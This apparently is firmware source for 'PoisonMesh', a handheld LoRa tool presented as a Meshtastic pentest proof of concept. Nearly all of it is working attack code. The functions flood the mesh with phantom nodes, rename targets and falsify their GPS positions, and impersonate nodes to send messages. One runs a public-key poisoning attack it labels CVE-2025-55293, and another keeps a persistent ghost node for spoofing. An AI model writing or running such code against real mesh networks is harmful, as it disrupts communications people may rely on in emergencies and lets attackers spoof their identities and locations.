    if (!ensureDb() || !radioUp(ctx)) { plora::end(); return; }
    ensureAttacker();
    int idx = selectNode(ctx, "Namechange - Node");
    if (idx < 0) { plora::end(); return; }
    pm2::DiscoveredNode t = db_->nodes[idx];
    char ln[40], ns[8];
    strncpy(ln, t.long_name, sizeof(ln) - 1); ln[sizeof(ln) - 1] = 0;
    strncpy(ns, t.short_name, sizeof(ns) - 1); ns[sizeof(ns) - 1] = 0;
    if (!textInput(ctx, "Long name:", ln, sizeof(ln))) { plora::end(); return; }
    if (!textInput(ctx, "Short name:", ns, sizeof(ns))) { plora::end(); return; }
    uint32_t hw = hwSelect(ctx); if (hw == 0) hw = pm2::random_hw_model();
    int ds = numInput(ctx, "Duration (s)", 30, 5, 300);
    if (ds < 0) { plora::end(); return; }
    uint8_t ch = pm2::channel_hash(presetIdx_);
    uint32_t sent = 0, start = millis(), dur = (uint32_t)ds * 1000;
    attackHeader(ctx, "Namechange");
    while (millis() - start < dur) {
      uint8_t ub[128];
      size_t ul = pm2::proto_build_user(ub, sizeof(ub), t.node_id, ln, ns, hw);
      if (ul > 0) { pm2::TxPacket pkt = pm2::build_packet(t.node_id, pm2::BROADCAST_ADDR, PM_PORTNUM_NODEINFO, ub, ul, pm2::DEFAULT_HOP_LIMIT, ch); if (pkt.valid) { plora::tx(pkt.data, pkt.len); sent++; } }
      attackCount(ctx, sent);
      if (stopReq()) break;
    }
    plora::end();
    waitCard(ctx, "Namechange", "Namechange finished", 0x07E0);
  }

  // V1 hwSelect(): board picker, BACK -> 0 (random).
  uint32_t hwSelect(Context& ctx) {
    static const char* names[PM_HW_MODELS_COUNT];
    for (size_t i = 0; i < PM_HW_MODELS_COUNT; i++) names[i] = pm2::HW_MODELS[i].name;
    int s = blockingSelect(ctx, "Select board", names, (int)PM_HW_MODELS_COUNT);
    return (s < 0) ? 0 : pm2::HW_MODELS[s].id;
  }

  // ---- Position Poison ----
  void runPosition(Context& ctx) {
    if (!ensureDb() || !radioUp(ctx)) { plora::end(); return; }
    ensureAttacker();
    int idx = selectNode(ctx, "Position Poison - Node");
    if (idx < 0) { plora::end(); return; }
    pm2::DiscoveredNode t = db_->nodes[idx];
    // V1 bespoke destination picker: 4 fixed presets, 16px rows, ;/. to move.
    Input* pin = board().input; int ds = 0; bool predraw = true; waitRelease(pin);
    for (;;) {
      pin->update();
      Nav pn = pin->next();
      if (pn == Nav::BACK) { plora::end(); return; }
      if (pn == Nav::UP)   { ds = (ds - 1 + pm2::DEST_COUNT) % pm2::DEST_COUNT; predraw = true; }
      if (pn == Nav::DOWN) { ds = (ds + 1) % pm2::DEST_COUNT; predraw = true; }
      if (pn == Nav::SELECT) break;
      if (predraw) {
        predraw = false;
        Display& d = ctx.display; d.clear(color::Black);
        d.setText(theme().menuTextFocus, color::Black, lay::title(d)); d.text(lay::px(d, 5), 0, "Poison Destination");
        for (int i = 0; i < pm2::DEST_COUNT; i++) {
          int y = lay::px(d, 15) + i * lay::px(d, 16);
          if (i == ds) { d.fillRect(0, y, d.width(), lay::px(d, 15), theme().menuSelBg); d.setText(theme().menuTextFocus, theme().menuSelBg, lay::body(d)); }
          else d.setText(theme().menuTextUnfoc, color::Black, lay::body(d));
          char b[36]; snprintf(b, sizeof(b), "%s %s", i == ds ? ">" : " ", pm2::DESTS[i].name);
          d.text(lay::px(d, 5), y, b);
        }
        d.flush();
      }
      delay(80);
    }
    float lat = pm2::DESTS[ds].lat, lon = pm2::DESTS[ds].lon; int32_t alt = pm2::DESTS[ds].alt;
    int durIn = numInput(ctx, "Duration (s)", 30, 5, 300);
    if (durIn < 0) { plora::end(); return; }
    uint8_t ch = pm2::channel_hash(presetIdx_);
    uint32_t sent = 0, start = millis(), dur = (uint32_t)durIn * 1000;
    attackHeader(ctx, "Position Poison");
    while (millis() - start < dur) {
      pm2::TxPacket pkt = pm2::attack_position_poison(t.node_id, lat, lon, alt, ch);
      if (pkt.valid) { plora::tx(pkt.data, pkt.len); sent++; }
      attackCount(ctx, sent);
      if (stopReq()) break;
    }
    plora::end();
    waitCard(ctx, "Position Poison", "Position Poison finished", 0x07E0);
  }

  // ---- Mesh Move (toggle: relocate + rename every discovered node) ----
  void runMeshMove(Context& ctx) {
    if (!ensureDb() || !radioUp(ctx)) { plora::end(); return; }
    ensureAttacker();
    uint8_t ch = pm2::channel_hash(presetIdx_);
    Input* in = board().input; bool active = false; uint32_t total = 0;
    uint8_t cursor = 0, tgt = 0; uint32_t activatedAt = 0, lastAction = 0;
    const uint32_t WAIT_FIRST = 60000, REPEAT = 30000; bool redraw = true;
    waitRelease(in);
    for (;;) {
      pumpRx();
      uint32_t now = millis();
      in->update();
      Nav n = in->next();
      if (n == Nav::BACK) break;
      if (n == Nav::SELECT) { active = !active; redraw = true; if (active) { activatedAt = now; lastAction = 0; cursor = 0; tgt = 0; } }
      if (active && db_->count > 0) {
        if (cursor >= db_->count) cursor = 0;
        bool fire = (lastAction == 0) ? (now - activatedAt >= WAIT_FIRST) : (now - lastAction >= REPEAT);
        if (fire) {
          pm2::DiscoveredNode& t = db_->nodes[cursor];
          uint8_t ub[128];
          size_t ul = pm2::proto_build_user(ub, sizeof(ub), t.node_id, "Moved", "MOV", pm2::random_hw_model());
          if (ul > 0) { pm2::TxPacket k = pm2::build_packet(t.node_id, pm2::BROADCAST_ADDR, PM_PORTNUM_NODEINFO, ub, ul, pm2::DEFAULT_HOP_LIMIT, ch); if (k.valid) plora::tx(k.data, k.len); }
          uint8_t pb[64];
          size_t pl = pm2::proto_build_position(pb, sizeof(pb), pm2::DESTS[tgt].lat, pm2::DESTS[tgt].lon, pm2::DESTS[tgt].alt);
          if (pl > 0) { pm2::TxPacket k = pm2::build_packet(t.node_id, pm2::BROADCAST_ADDR, PM_PORTNUM_POSITION, pb, pl, pm2::DEFAULT_HOP_LIMIT, ch); if (k.valid) plora::tx(k.data, k.len); }
          total++; lastAction = now; cursor = (cursor + 1) % db_->count; tgt = (tgt + 1) % pm2::DEST_COUNT;
          redraw = true;
        }
      }
      if (redraw) {
        redraw = false; attackHeader(ctx, "Mesh Move");
        Display& d = ctx.display; d.setText(active ? color::Green : color::Gray, color::Black, lay::body(d));
        d.text(lay::px(d, 5), lay::px(d, 22), active ? "[ ACTIVE ]" : "[ stopped ]");
        d.setText(theme().menuTextUnfoc, color::Black, lay::body(d));
        char b[42];
        if (db_->count == 0) d.text(lay::px(d, 5), lay::px(d, 36), "Listening for nodes...");
        else { snprintf(b, sizeof(b), "%u/%u: %.*s", cursor + 1, db_->count, lay::fit(18, d.width() / 6 - 8), db_->nodes[cursor].long_name); d.text(lay::px(d, 5), lay::px(d, 36), b); }
        snprintf(b, sizeof(b), "Attacks: %lu", (unsigned long)total); d.text(lay::px(d, 5), lay::px(d, 50), b);
        d.text(lay::px(d, 5), lay::px(d, 64), "ENTER ON/OFF"); d.flush();
      }
      delay(60);
    }
    plora::end();
  }

  // ---- Mesh Impersonator (text message as a target node, repeat count) ----
  void runImpersonator(Context& ctx) {
    if (!ensureDb() || !radioUp(ctx)) { plora::end(); return; }
    ensureAttacker();
    int idx = selectNode(ctx, "Impersonator - Node");
    if (idx < 0) { plora::end(); return; }
    pm2::DiscoveredNode t = db_->nodes[idx];
    char msg[200] = "";
    if (!textInput(ctx, "Message:", msg, sizeof(msg))) { plora::end(); return; }
    int ct = numInput(ctx, "Message count", 1, 1, 100);
    if (ct < 0) { plora::end(); return; }
    uint8_t ch = pm2::channel_hash(presetIdx_);
    attackHeader(ctx, "Mesh Impersonator");
    Input* in = board().input;
    for (uint32_t i = 0; i < (uint32_t)ct; i++) {
      pm2::TxPacket pkt = pm2::build_packet(t.node_id, pm2::BROADCAST_ADDR, PM_PORTNUM_TEXT_MESSAGE, (const uint8_t*)msg, strlen(msg), pm2::DEFAULT_HOP_LIMIT, ch);
      if (pkt.valid) plora::tx(pkt.data, pkt.len);
      Display& d = ctx.display; d.fillRect(0, lay::px(d, 20), d.width(), lay::px(d, 24), color::Black);
      d.setText(theme().menuTextUnfoc, color::Black, lay::body(d));
      char b[32]; snprintf(b, sizeof(b), "Sent %lu / %d", (unsigned long)(i + 1), ct); d.text(lay::px(d, 5), lay::px(d, 24), b); d.flush();
      bool brk = false; uint32_t ws = millis();
      while (millis() - ws < 500) { in->update(); if (in->next() == Nav::BACK) { brk = true; break; } delay(10); }
      if (brk) break;
    }
    plora::end();
    waitCard(ctx, "Mesh Impersonator", "Impersonator finished", 0x07E0);
  }

  // ---- PKI Poison (CVE-2025-55293) ----
  void runPki(Context& ctx) {
    if (!ensureDb() || !radioUp(ctx)) { plora::end(); return; }
    ensureAttacker();
    int idx = selectNode(ctx, "PKI Poison - Node");
    if (idx < 0) { plora::end(); return; }
    pm2::DiscoveredNode t = db_->nodes[idx];
    int ds = numInput(ctx, "Duration (s)", 30, 5, 300);
    if (ds < 0) { plora::end(); return; }
    uint8_t ch = pm2::channel_hash(presetIdx_);
    uint32_t sent = 0, start = millis(), dur = (uint32_t)ds * 1000;
    attackHeader(ctx, "PKI Poison");
    while (millis() - start < dur) {
      pm2::TxPacket pkt = pm2::attack_pki_poison(t.node_id, t.long_name, t.short_name, ch);
      if (pkt.valid) { plora::tx(pkt.data, pkt.len); sent++; }
      attackCount(ctx, sent);
      if (stopReq()) break;
    }
    plora::end();
    waitCard(ctx, "PKI Poison", "PKI Poison finished", 0x07E0);
  }

  // ---- ChattyMesh (toggle: random text as random heard nodes) ----
  void runChatty(Context& ctx) {
    if (!ensureDb() || !radioUp(ctx)) { plora::end(); return; }
    ensureAttacker();
    uint8_t ch = pm2::channel_hash(presetIdx_);
    static const char ALPHABET[] = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789 .!?";
    Input* in = board().input; bool active = false; uint32_t sent = 0, last = 0, cur = 2000;
    const uint32_t IMIN = 2000, IMAX = 6000; bool redraw = true;
    waitRelease(in);
    for (;;) {
      pumpRx();
      in->update();
      Nav n = in->next();
      if (n == Nav::BACK) break;
      if (n == Nav::SELECT) { active = !active; if (active) last = millis() - IMIN; redraw = true; }
      if (active && db_->count > 0 && millis() - last >= cur) {
        uint32_t vi = esp_random() % db_->count;
        pm2::DiscoveredNode& v = db_->nodes[vi];
        uint8_t ml = 8 + (uint8_t)(esp_random() % 57); char m[65];
        for (uint8_t i = 0; i < ml; i++) m[i] = ALPHABET[esp_random() % (sizeof(ALPHABET) - 1)];
        m[ml] = 0;
        pm2::TxPacket pkt = pm2::build_packet(v.node_id, pm2::BROADCAST_ADDR, PM_PORTNUM_TEXT_MESSAGE, (const uint8_t*)m, ml, pm2::DEFAULT_HOP_LIMIT, ch);
        if (pkt.valid) { plora::tx(pkt.data, pkt.len); sent++; }
        last = millis(); cur = IMIN + (esp_random() % (IMAX - IMIN + 1)); redraw = true;
      }
      if (redraw) {
        redraw = false; attackHeader(ctx, "ChattyMesh");
        Display& d = ctx.display; d.setText(active ? color::Green : color::Gray, color::Black, lay::body(d));
        d.text(lay::px(d, 5), lay::px(d, 22), active ? "[ ACTIVE ]" : "[ stopped ]");
        d.setText(theme().menuTextUnfoc, color::Black, lay::body(d));
        char b[36]; snprintf(b, sizeof(b), "Messages: %lu", (unsigned long)sent); d.text(lay::px(d, 5), lay::px(d, 36), b);
        snprintf(b, sizeof(b), "Nodes in range: %u", db_->count); d.text(lay::px(d, 5), lay::px(d, 50), b);
        d.text(lay::px(d, 5), lay::px(d, 64), "ENTER ON/OFF"); d.flush();
      }
      delay(60);
    }
    plora::end();
  }

  // ---- GhostMesh (persistent phantom node with X25519-derived id) ----
  void runGhost(Context& ctx) {
    if (!radioUp(ctx)) { plora::end(); return; }
    ensureAttacker();
    uint8_t ch = pm2::channel_hash(presetIdx_);
    if (!ghostExists_) {
      ghostHw_ = pm2::random_hw_model(); uint8_t priv[32];
      if (!pm2::x25519_keypair(ghostPub_, priv)) { ghostId_ = pm2::random_node_id(); memset(ghostPub_, 0, 32); }
      else { ghostId_ = pm2::crc32_ieee(ghostPub_, 32); if (ghostId_ == 0) ghostId_ = 1; }
      snprintf(ghostLong_, sizeof(ghostLong_), "Ghost-%04X", (uint16_t)ghostId_);
      snprintf(ghostShort_, sizeof(ghostShort_), "G%03X", (uint16_t)ghostId_ & 0xFFF);
      if (!textInput(ctx, "Long name:", ghostLong_, sizeof(ghostLong_))) { plora::end(); return; }
      if (!textInput(ctx, "Short name:", ghostShort_, sizeof(ghostShort_))) { plora::end(); return; }
      ghostExists_ = true;
    }
    Input* in = board().input; int sel = 1; bool redraw = true;
    static const char* OPTS[] = { "< Back", "Send message", "Re-announce node" };
    const int OPT_N = 3; waitRelease(in);
    for (;;) {
      in->update();
      Nav n = in->next();
      if (n == Nav::BACK) break;
      if (n == Nav::UP)   { if (sel > 0) sel--; redraw = true; }
      if (n == Nav::DOWN) { if (sel < OPT_N - 1) sel++; redraw = true; }
      if (n == Nav::SELECT) {
        if (sel == 0) break;
        else if (sel == 2) {
          uint8_t ub[128];
          size_t ul = pm2::proto_build_user(ub, sizeof(ub), ghostId_, ghostLong_, ghostShort_, ghostHw_, ghostPub_, 32);
          if (ul > 0) { pm2::TxPacket pkt = pm2::build_packet(ghostId_, pm2::BROADCAST_ADDR, PM_PORTNUM_NODEINFO, ub, ul, pm2::DEFAULT_HOP_LIMIT, ch); if (pkt.valid) plora::tx(pkt.data, pkt.len); }
          waitCard(ctx, "GhostMesh", "Node announced", 0x07E0); redraw = true;
        } else {
          char msg[200] = "";
          if (textInput(ctx, "Message:", msg, sizeof(msg)) && msg[0]) {
            pm2::TxPacket pkt = pm2::build_packet(ghostId_, pm2::BROADCAST_ADDR, PM_PORTNUM_TEXT_MESSAGE, (const uint8_t*)msg, strlen(msg), pm2::DEFAULT_HOP_LIMIT, ch);
            if (pkt.valid) plora::tx(pkt.data, pkt.len);
            waitCard(ctx, "GhostMesh", "Message sent", 0x07E0);
          }
          redraw = true;
        }
      }
      if (redraw) {
        redraw = false; Display& d = ctx.display; d.clear(color::Black);
        d.setText(theme().menuTextFocus, color::Black, lay::title(d)); d.text(lay::px(d, 5), 0, "GhostMesh");
        d.setText(theme().menuTextUnfoc, color::Black, lay::body(d));
        char b[42]; snprintf(b, sizeof(b), "Node: %.*s", lay::fit(26, d.width() / 6 - 6), ghostLong_); d.text(lay::px(d, 5), lay::px(d, 18), b);
        snprintf(b, sizeof(b), "id: !%08lx  hw: %lu", (unsigned long)ghostId_, (unsigned long)ghostHw_); d.text(lay::px(d, 5), lay::px(d, 30), b);
        for (int i = 0; i < OPT_N; i++) {
          int y = lay::px(d, 44) + i * lay::px(d, 14);
          if (i == sel) { d.fillRect(0, y, d.width(), lay::px(d, 13), theme().menuSelBg); d.setText(theme().menuTextFocus, theme().menuSelBg, lay::body(d)); }
          else d.setText(theme().menuTextUnfoc, color::Black, lay::body(d));
          snprintf(b, sizeof(b), "%c %s", i == sel ? '>' : ' ', OPTS[i]); d.text(lay::px(d, 5), y + lay::px(d, 1), b);
        }
        d.flush();
      }
      delay(60);
    }
    plora::end();
  }

  // ---- Flood Nodes (V1 ui_flood: node-count + duration, blocking) ----
  void runFlood(Context& ctx) {
    if (!radioUp(ctx)) { plora::end(); return; }
    ensureAttacker();
    uint8_t ch = pm2::channel_hash(presetIdx_);
    uint8_t p  = presetIdx_ < 9 ? presetIdx_ : 5;
    int nc = numInput(ctx, "Node count", 50, 1, 1000);
    if (nc < 0) { plora::end(); return; }
    uint32_t node_count = (uint32_t)nc;
    uint32_t min_s = pm2::flood_min_duration_s(node_count, p);
    int ds = numInput(ctx, "Duration (s)", (long)min_s + 5, (long)min_s, 600);
    if (ds < 0) { plora::end(); return; }
    uint32_t sent = 0, dur_ms = (uint32_t)ds * 1000, start = millis();
    uint32_t delayMs = pm2::FLOOD_INTER_PKT_DELAY_MS[p];
    attackHeader(ctx, "Flood Nodes");
    while (millis() - start < dur_ms && sent < node_count) {
      pm2::TxPacket pkt = pm2::attack_flood_node(ch);
      if (pkt.valid) { plora::tx(pkt.data, pkt.len); sent++; delay(delayMs); }
      Display& d = ctx.display; d.fillRect(0, lay::px(d, 20), d.width(), lay::px(d, 30), color::Black);
      d.setText(theme().menuTextUnfoc, color::Black, lay::title(d));
      char b[32]; snprintf(b, sizeof(b), "Sent: %lu / %lu", (unsigned long)sent, (unsigned long)node_count);
      d.text(lay::px(d, 5), lay::px(d, 26), b); d.flush();
      if (stopReq()) break;
    }
    plora::end();
    waitCard(ctx, "Flood Nodes", "Flood Nodes finished", 0x07E0);
  }

  bool startTx(Context& ctx, Run which) {
    if (!configured_) { showMsg(ctx, "Configure Setup LoRa (RF) first"); return true; }
    const pm2::MeshPreset& p = pm2::PRESETS[presetIdx_];
    int8_t pwr = (int8_t)pm2::REGIONS[regionIdx_].maxPower; if (pwr > 22) pwr = 22;
    if (!plora::begin(curFreq(), p.bwKHz, p.sf, p.cr, pm2::SYNC_WORD, pwr, 16, 2)) {
      showMsg(ctx, "SX1262 radio not detected"); return true;
    }
    plora::startRx();
    sent_ = 0; lastTx_ = 0; lastDraw_ = 0; growActive_ = false;
    run_ = which;
    if (which == R_FLOOD) drawFlood(ctx);
    else                  drawGrow(ctx);
    return true;
  }

  void showMsg(Context& ctx, const char* m) {
    strncpy(msg_, m, sizeof(msg_) - 1); msg_[sizeof(msg_) - 1] = 0;
    run_ = R_MSG;
    drawCard(ctx, "PoisonMesh", msg_, 0xFD20);
  }

  // ---- Flood Nodes: phantom NODEINFO injection until BACK ----
  Tick loopFlood(Context& ctx) {
    if (ctx.nav == Nav::BACK) return Tick::DONE;
    uint8_t p = presetIdx_ < 9 ? presetIdx_ : 5;
    uint32_t delayMs = pm2::FLOOD_INTER_PKT_DELAY_MS[p];
    uint32_t now = millis();
    if (now - lastTx_ >= delayMs) {
      lastTx_ = now;
      pm2::TxPacket pkt = pm2::attack_flood_node(pm2::channel_hash(presetIdx_));
      if (pkt.valid && plora::tx(pkt.data, pkt.len) == 0) sent_++;
      drawFlood(ctx);
    }
    return Tick::CONTINUE;
  }

  // ---- MeshGrow: toggle auto node+position injection ----
  Tick loopGrow(Context& ctx) {
    if (ctx.nav == Nav::BACK) return Tick::DONE;
    if (ctx.nav == Nav::SELECT) { growActive_ = !growActive_; lastTx_ = millis() - 10000; drawGrow(ctx); }
    if (growActive_ && millis() - lastTx_ >= 10000) {
      lastTx_ = millis();
      uint8_t ch = pm2::channel_hash(presetIdx_);
      float lat = ((float)(int32_t)(esp_random() % 160000000) / 1000000.0f) - 80.0f;
      float lon = ((float)(int32_t)(esp_random() % 360000000) / 1000000.0f) - 180.0f;
      uint32_t fid = pm2::random_node_id();
      char ln[24], sn[5];
      snprintf(ln, sizeof(ln), "Node-%04X", (uint16_t)fid);
      snprintf(sn, sizeof(sn), "%04X", (uint16_t)fid);
      uint8_t ub[128];
      size_t ul = pm2::proto_build_user(ub, sizeof(ub), fid, ln, sn, pm2::random_hw_model());
      if (ul > 0) { pm2::TxPacket k = pm2::build_packet(fid, pm2::BROADCAST_ADDR, PM_PORTNUM_NODEINFO, ub, ul, pm2::DEFAULT_HOP_LIMIT, ch); if (k.valid) plora::tx(k.data, k.len); }
      uint8_t pb[64];
      size_t pl = pm2::proto_build_position(pb, sizeof(pb), lat, lon, (int32_t)(esp_random() % 500));
      if (pl > 0) { pm2::TxPacket k = pm2::build_packet(fid, pm2::BROADCAST_ADDR, PM_PORTNUM_POSITION, pb, pl, pm2::DEFAULT_HOP_LIMIT, ch); if (k.valid) plora::tx(k.data, k.len); }
      sent_++;
      drawGrow(ctx);
    }
    return Tick::CONTINUE;
  }

  // ---- Setup LoRa (RF): region / preset / slot selector ----
  Tick loopSetup(Context& ctx) {
    switch (ctx.nav) {
      case Nav::BACK:   return Tick::DONE;                 // cancel, keep old cfg
      case Nav::SELECT: configured_ = true; return Tick::DONE;
      case Nav::UP:     setupField_ = (setupField_ + 2) % 3; drawSetup(ctx); break;
      case Nav::DOWN:   setupField_ = (setupField_ + 1) % 3; drawSetup(ctx); break;
      case Nav::LEFT:
        if (setupField_ == 0) { regionIdx_ = (regionIdx_ - 1 + pm2::NUM_REGIONS) % pm2::NUM_REGIONS; slot_ = 1; }
        else if (setupField_ == 1) { presetIdx_ = (presetIdx_ - 1 + pm2::NUM_PRESETS) % pm2::NUM_PRESETS; slot_ = 1; }
        else if (slot_ > 1) slot_--;
        drawSetup(ctx); break;
      case Nav::RIGHT:
        if (setupField_ == 0) { regionIdx_ = (regionIdx_ + 1) % pm2::NUM_REGIONS; slot_ = 1; }
        else if (setupField_ == 1) { presetIdx_ = (presetIdx_ + 1) % pm2::NUM_PRESETS; slot_ = 1; }
        else { uint16_t ns = pm2::calc_num_slots(regionIdx_, presetIdx_); if (slot_ < ns) slot_++; }
        drawSetup(ctx); break;
      default: break;
    }
    // 'e' (in the stick PICKSET) cycles the focused field forward: StickS3 has no LEFT/RIGHT to edit
    // and SELECT must stay "confirm" (Cardputer parity). Same forward step as Nav::RIGHT.
    if (ctx.key == 'e' || ctx.key == 'E') {
      if (setupField_ == 0) { regionIdx_ = (regionIdx_ + 1) % pm2::NUM_REGIONS; slot_ = 1; }
      else if (setupField_ == 1) { presetIdx_ = (presetIdx_ + 1) % pm2::NUM_PRESETS; slot_ = 1; }
      else { uint16_t ns = pm2::calc_num_slots(regionIdx_, presetIdx_); if (slot_ < ns) slot_++; }
      drawSetup(ctx);
    }
    return Tick::CONTINUE;
  }

  // ---- drawing (Display facade) ----
  void header(Display& d, const char* title) {
    d.clear(color::Black);
    d.setText(theme().menuTextFocus, color::Black, lay::title(d)); d.text(lay::px(d, 5), lay::px(d, 2), title);
  }
  void footer(Display& d, const char* s) {
    d.setText(color::DarkGray, color::Black, lay::body(d)); d.text(lay::px(d, 5), d.height() - lay::px(d, 12), s); d.flush();
  }

  void drawFlood(Context& ctx) {
    Display& d = ctx.display; header(d, "Flood Nodes");
    char b[40];
    d.setText(color::White, color::Black, lay::body(d));
    snprintf(b, sizeof(b), "freq %.3f  SF%u  ch %02X", curFreq(), pm2::PRESETS[presetIdx_].sf, pm2::channel_hash(presetIdx_));
    d.text(lay::px(d, 5), lay::px(d, 26), b);
    snprintf(b, sizeof(b), "Injected: %lu", (unsigned long)sent_);
    d.setText(color::Green, color::Black, lay::title(d)); d.text(lay::px(d, 5), lay::px(d, 44), b);
    footer(d, "BACK = stop");
  }

  void drawGrow(Context& ctx) {
    Display& d = ctx.display; header(d, "MeshGrow");
    char b[40];
    d.setText(growActive_ ? color::Green : color::Gray, color::Black, lay::body(d));
    d.text(lay::px(d, 5), lay::px(d, 26), growActive_ ? "[ ACTIVE ]" : "[ stopped ]");
    d.setText(color::White, color::Black, lay::body(d));
    snprintf(b, sizeof(b), "Nodes grown: %lu", (unsigned long)sent_);
    d.text(lay::px(d, 5), lay::px(d, 42), b);
    footer(d, d.width() < 240 ? "SEL on/off BACK stop" : "SELECT on/off   BACK = stop");
  }

  void drawSetup(Context& ctx) {
    Display& d = ctx.display; d.clear(color::Black);
    const pm2::MeshRegion& r = pm2::REGIONS[regionIdx_];
    const pm2::MeshPreset& p = pm2::PRESETS[presetIdx_];
    uint16_t ns = pm2::calc_num_slots(regionIdx_, presetIdx_); if (ns < 1) ns = 1;
    if (slot_ > ns) slot_ = ns;
    char b[56];
    d.setText(theme().menuTextFocus, color::Black, lay::title(d)); d.text(lay::px(d, 5), 0, "Setup LoRa (RF)");
    d.setText(setupField_ == 0 ? color::Yellow : theme().menuTextUnfoc, color::Black, lay::body(d));
    snprintf(b, sizeof(b), "%c Region: %-7s %.1f-%.1f MHz", setupField_ == 0 ? '>' : ' ', r.name, r.freqStart, r.freqEnd);
    d.text(lay::px(d, 5), lay::px(d, 22), b);
    d.setText(setupField_ == 1 ? color::Yellow : theme().menuTextUnfoc, color::Black, lay::body(d));
    snprintf(b, sizeof(b), "%c Preset: %-12s", setupField_ == 1 ? '>' : ' ', p.name);
    d.text(lay::px(d, 5), lay::px(d, 34), b);
    d.setText(setupField_ == 2 ? color::Yellow : theme().menuTextUnfoc, color::Black, lay::body(d));
    snprintf(b, sizeof(b), "%c Slot: %u / %u", setupField_ == 2 ? '>' : ' ', (unsigned)slot_, ns);
    d.text(lay::px(d, 5), lay::px(d, 46), b);
    d.setText(theme().menuTextUnfoc, color::Black, lay::body(d));
    snprintf(b, sizeof(b), "  Freq: %.3f MHz", curFreq());
    d.text(lay::px(d, 5), lay::px(d, 62), b);
    snprintf(b, sizeof(b), "  SF%u  BW %.1f kHz  CR 4/%u  TX %u dBm", p.sf, p.bwKHz, p.cr, r.maxPower);
    d.text(lay::px(d, 5), lay::px(d, 74), b);
    d.setText(0x5AEB, color::Black, lay::body(d));
    d.text(lay::px(d, 5), d.height() - lay::px(d, 35), "; .  field");
    d.text(lay::px(d, 5), d.height() - lay::px(d, 23), ", /  value");
    d.text(lay::px(d, 5), d.height() - lay::px(d, 11), "ENTER save   BKSP back");
    d.flush();
  }

  static constexpr int kCount = 12;
  static const poison::PEntry kEntries[kCount];
};

inline const poison::PEntry PoisonMeshModule::kEntries[PoisonMeshModule::kCount] = {
  { "Live Nodes",
    "Passive real-time list of Meshtastic nodes heard on the mesh: name, RSSI, age, GPS flag. Receive only, no injection.", true },
  { "Flood Nodes",
    "Mass injection of phantom nodes with random names and hardware ids to pollute the mesh node DB.", true },
  { "MeshGrow",
    "Periodic injection of nodes at random GPS positions. Toggle ON / OFF.", true },
  { "Namechange",
    "Rename an existing node, choosing an arbitrary board / hardware model.", true },
  { "Position Poison",
    "Relocate a target node to a preset destination (Malvinas, Egypt, Australia, Rome).", true },
  { "Mesh Move",
    "Auto-relocate every discovered node, renaming each one as 'Moved'.", true },
  { "Mesh Impersonator",
    "Impersonate a node to send text messages, with optional repeat count.", true },
  { "PKI Poison",
    "CVE-2025-55293: wipe a target node's stored public key, breaking PKI and enabling identity spoofing.", true },
  { "ChattyMesh",
    "Continuous impersonation of random nodes with random text. Toggle ON / OFF, random 2-6 s delay.", true },
  { "GhostMesh",
    "Persistent phantom node (manual name + X25519 key derived from the node id) to spoof messages for the whole session.", true },
  { "Setup LoRa (RF)",
    "LoRa region + modem preset. Regions US..JP; presets ShortTurbo..VeryLongSlow (default LongFast).\n"
    "Channel frequency is derived from region + preset and applied to the SX1262.", true },
  { "About PoisonMesh",
    "Meshtastic LoRa pentest PoC by Teno.\n"
    "HW: Cardputer ADV + Cap LoRa-1262\n"
    "(SX1262, 850-960 MHz).\n"
    "CVE-2024-51500: LoRa amp / DoS.\n"
    "CVE-2025-55293: PKI key poisoning.\n"
    "Authorized use only.", false },
};

}  // namespace evil
